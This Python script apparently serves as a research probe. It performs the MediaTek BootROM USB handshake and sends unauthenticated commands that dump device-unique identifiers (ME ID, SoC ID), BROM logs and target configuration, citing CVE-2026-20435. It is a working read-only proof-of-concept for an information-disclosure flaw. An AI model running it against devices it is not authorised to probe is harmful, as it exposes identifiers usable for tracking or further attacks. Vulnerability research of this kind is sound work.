"""Probe 06 - unauthenticated BROM information disclosure.

CVE-2026-20435 (MT6897 preloader, CWE-522) is about protocol commands that
return device-unique identifiers without any authentication. The BROM answers
the same command set before any SLA/DA/AUTH_FILE step, so these identifiers
are reachable in BROM mode with no key material at all.

The BROM accepts the A0 0A 50 05 handshake only in its initial state, so every
command gets a fresh session: connect -> handshake -> one command -> drop.

Read-only: no writes, no DA, no jumps.
"""
import sys
import time

from brom_usb import Log, bulk_read, bulk_write, hx, release, wait_device

log = Log("p06_identifiers")


def session():
    dev = wait_device(timeout=20)
    if dev is None:
        return None
    try:
        import usb.util
        usb.util.claim_interface(dev, 1)
    except Exception:
        pass
    try:
        dev.ctrl_transfer(0x21, 0x20, 0, 0, bytes([0x00, 0x60, 0x24, 0x00, 0x00, 0x00, 0x08]), timeout=500)
        dev.ctrl_transfer(0x21, 0x22, 0x03, 0, b"", timeout=500)
    except Exception:
        pass
    seq = b"\xA0\x0A\x50\x05"
    i = 0
    tries = 0
    while i < 4 and tries < 40:
        tries += 1
        try:
            bulk_write(dev, seq[i:i + 1], timeout=500)
            r = bulk_read(dev, 1, timeout=500)
        except Exception:
            release(dev)
            return None
        if r and r[-1] == (~seq[i] & 0xFF):
            i += 1
        else:
            i = 0
    if i != 4:
        release(dev)
        return None
    return dev


def new_session(retries=10):
    for _ in range(retries):
        dev = session()
        if dev is not None:
            return dev
        time.sleep(1.5)
    return None


def rd(dev, n=0x200, t=1500):
    try:
        return bytes(dev.read(0x81, 0x200, timeout=t))
    except Exception:
        return b""


def echo(dev, data):
    if isinstance(data, int):
        data = bytes([data])
    bulk_write(dev, data, timeout=500)
    return rd(dev, len(data), 1500) == data


def dump(tag, data):
    if not data:
        log(f"{tag}: <empty>")
        return
    txt = "".join(chr(b) if 32 <= b < 127 else "." for b in data)
    log(f"{tag}: {len(data)} bytes")
    log(f"{tag} hex  : {hx(data, 256)}")
    log(f"{tag} ascii: {txt}")
    for enc in ("utf-8", "utf-16-le"):
        try:
            log(f"{tag} as {enc}: {data.decode(enc, errors='replace')}")
        except Exception:
            pass


def get_len_prefixed(dev, tag, length_bytes=4):
    ln = rd(dev, length_bytes, 2000)
    dump(f"{tag} len", ln)
    if len(ln) != length_bytes:
        return b""
    n = int.from_bytes(ln, "big")
    log(f"{tag} announced length {n}")
    if not (0 < n <= 0x100000):
        return b""
    body = b""
    t0 = time.time()
    while len(body) < n and time.time() - t0 < 6:
        body += rd(dev, 0x200, 800)
    dump(f"{tag} body", body)
    return body


# ------------------------------------------------------------- identifiers
for cmdbyte, tag, out in ((0xE1, "GET_ME_ID(0xE1)", "me_id.bin"),
                          (0xE7, "GET_SOC_ID(0xE7)", "soc_id.bin")):
    log(f"\n## {tag}")
    dev = new_session()
    if dev is None:
        log("no session")
        continue
    ok = echo(dev, 0xFE)
    log(f"{tag} preamble 0xFE echo ok={ok}")
    if not ok:
        release(dev)
        continue
    ok = echo(dev, cmdbyte)
    log(f"{tag} echo ok={ok}")
    body = get_len_prefixed(dev, tag)
    if body:
        st = rd(dev, 2, 1000)
        dump(f"{tag} status", st)
        with open(out, "wb") as f:
            f.write(body)
        log(f"{tag} written to {out}")
    release(dev)

# -------------------------------------------------------------- brom log
for cmdbyte, tag, out in ((0xDF, "GET_BROM_LOG_NEW(0xDF)", "brom_log_df.bin"),
                          (0xDD, "BROM_DEBUGLOG(0xDD)", "brom_log_dd.bin")):
    log(f"\n## {tag}")
    dev = new_session()
    if dev is None:
        log("no session")
        continue
    ok = echo(dev, cmdbyte)
    log(f"{tag} echo ok={ok}")
    if ok:
        body = get_len_prefixed(dev, tag)
        if body:
            with open(out, "wb") as f:
                f.write(body)
            log(f"{tag} written to {out}")
    release(dev)

# --------------------------------------------------------- target config
log("\n## GET_TARGET_CONFIG(0xD8)")
dev = new_session()
if dev is not None:
    ok = echo(dev, 0xD8)
    log(f"echo ok={ok}")
    if ok:
        dump("target config", rd(dev, 0x200, 2000))
    release(dev)

log("log:", log.path)
